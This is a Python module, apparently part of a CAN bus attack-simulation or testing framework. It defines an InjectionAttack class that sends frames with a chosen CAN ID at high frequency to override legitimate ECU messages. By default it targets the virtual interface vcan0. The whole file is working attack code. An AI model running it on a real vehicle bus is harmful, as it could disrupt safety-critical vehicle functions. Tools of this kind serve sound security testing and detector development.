"""Message Injection Attack - Inject frames with a specific CAN ID."""
import time
from .base_attack import BaseAttack, AttackResult


class InjectionAttack(BaseAttack):
    """Inject frames with a specific CAN ID at high frequency.

    Targets a single ID to override legitimate ECU messages.
    This is the most common CAN bus attack type.
    """

    def __init__(self, interface: str = "vcan0",
                 target_id: int = 0x2A4,
                 payload: bytes = b'\xDE\xAD\xBE\xEF\x00\x00\x00\x00',
                 rate_hz: float = 50.0):
        """Initialize injection attack.

        Args:
            interface: CAN interface name
            target_id: CAN ID to inject (default: 0x2A4)
            payload: 8-byte payload (default: DEADBEEF pattern)
            rate_hz: Injection rate in Hz (default: 50)
        """
        super().__init__(interface)
        self.target_id = target_id
        self.payload = payload[:8].ljust(8, b'\x00')  # Ensure 8 bytes
        self.interval = 1.0 / rate_hz

    def execute(self, duration_s: float = 5.0) -> AttackResult:
        """Execute injection attack for specified duration.

        Args:
            duration_s: Attack duration in seconds

        Returns:
            AttackResult with attack statistics
        """
        count = 0
        start = time.time()
        end_time = start + duration_s
        next_send = time.perf_counter()

        while time.time() < end_time:
            if self._send(self.target_id, self.payload):
                count += 1
            next_send += self.interval
            sleep_time = next_send - time.perf_counter()
            if sleep_time > 0:
                time.sleep(sleep_time)

        return AttackResult(
            attack_type="injection",
            start_time=start,
            end_time=time.time(),
            frames_injected=count,
            injected_ids=[self.target_id],
            description=f"Injected ID 0x{self.target_id:03X} at "
                       f"{1.0/self.interval:.0f} Hz for {duration_s}s"
        )
